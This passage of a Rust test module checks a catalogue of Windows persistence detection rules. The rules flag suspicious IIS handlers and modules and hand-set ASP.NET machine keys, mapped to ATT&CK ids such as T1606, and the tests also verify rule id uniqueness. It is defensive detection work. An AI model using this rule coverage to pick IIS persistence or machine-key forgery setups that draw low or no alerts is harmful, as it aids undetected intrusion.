        // a row with no arrow (no path was written) is still read
        assert!(ids(IIS, "Contoso.Web.Tap, Contoso.Web").contains(&"H1030"));
        assert!(!ids(IIS, "System.Web.Handlers.TraceHandler").contains(&"H1030"));
        let module = ids("windows:persistence:iis_module", "Contoso.Web.Tap, Contoso.Web");
        assert!(!module.contains(&"H1030") && !module.contains(&"H1031"), "{module:?}");
    }

    /// A key of ASP.NET in the configuration says where to look, and nothing else speaks of its text.
    #[test]
    fn a_machine_key_in_the_configuration_is_a_low_rule_and_no_other() {
        const KEY: &str = "windows:persistence:iis_machine_key";
        for said in [
            "machineKey: validationKey set by hand (128 characters), decryptionKey set by hand (64 characters), validation HMACSHA256, decryption AES",
            "machineKey: validationKey set by hand (64 characters), decryptionKey generated by ASP.NET",
        ] {
            assert_eq!(ids(KEY, said), vec!["H1032"], "{said}");
        }
        assert_eq!((by_id("H1032").unwrap().level, by_id("H1032").unwrap().attack), (Level::Low, "T1606"));
        assert!(!ids("windows:persistence:iis_handler", "machineKey: validationKey set by hand (64 characters)").contains(&"H1032"));
    }

    /// Every rule of the catalogue, the later ones too, has one id of its own.
    #[test]
    fn every_rule_of_the_catalogue_has_its_own_id() {
        let every = all();
        let mut seen = std::collections::HashSet::new();
        for r in &every {
            assert!(seen.insert(r.id), "duplicate {}", r.id);
            assert!(r.id.len() == 5 && (r.id.starts_with("H1") || r.id.starts_with("H2") || r.id.starts_with("H3")), "{}", r.id);
            assert!(r.attack.starts_with('T') && !r.title.is_empty(), "{}", r.id);
        }
        assert_eq!(every.len(), RULES.len() + LATER.len());
        assert_eq!(every.iter().filter(|r| r.id.starts_with("H1")).map(|r| r.id).max(), Some("H1033"));
    }
}
